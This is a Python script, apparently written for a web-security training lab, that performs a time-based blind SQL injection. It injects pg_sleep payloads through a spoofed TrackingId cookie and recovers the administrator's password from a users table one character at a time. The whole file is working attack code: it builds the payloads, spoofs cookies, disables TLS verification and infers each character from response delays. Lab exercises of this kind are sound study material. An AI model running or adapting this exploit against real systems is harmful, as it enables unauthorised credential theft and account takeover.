import sys
import time
import requests
import urllib3
from requests.utils import quote

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# 1. Update this URL if your lab instance timed out and changed
TARGET_URL = ""

# 2. Get fresh cookies from Burp Suite right before running
BASE_TRACKING_ID = ""
SESSION_COOKIE = ""

# Expected alphanumeric character set
CHARSET = "abcdefghijklmnopqrstuvwxyz0123456789"

def extract_password():
    password = ""
    password_length = 20  
    
    print(f"[*] Starting robust linear extraction...")
    
    for position in range(1, password_length + 1):
        found_character = False
        
        for char in CHARSET:
            # Our clean query structure
            sql_payload = f"'; SELECT CASE WHEN (username='administrator' AND SUBSTRING(password,{position},1)='{char}') THEN pg_sleep(5) ELSE pg_sleep(0) END FROM users--"
            
            # URL encode the payload correctly so characters like ' and ; don't break the HTTP request
            encoded_payload = quote(sql_payload)
            
            spoofed_cookies = {
                "TrackingId": f"{BASE_TRACKING_ID}{encoded_payload}",
                "session": SESSION_COOKIE
            }
            
            start_time = time.time()
            try:
                # Send the request without using pre-defined dict copies to prevent mixups
                requests.get(TARGET_URL, cookies=spoofed_cookies, timeout=15, verify=False)
            except requests.exceptions.RequestException as e:
                print(f"\n[!] Connection error: {e}")
                continue

            duration = time.time() - start_time
            
            # If the response takes 4.5+ seconds, we hit a match!
            if duration >= 4.5:
                password += char
                sys.stdout.write(f"\r[+] Password so far: {password}")
                sys.stdout.flush()
                found_character = True
                break 
                
        if not found_character:
            print(f"\n[!] Error: No match for position {position}. Check cookie validity.")
            return

    print(f"\n\n[!] Extraction complete! Password: {password}")

if __name__ == "__main__":
    extract_password()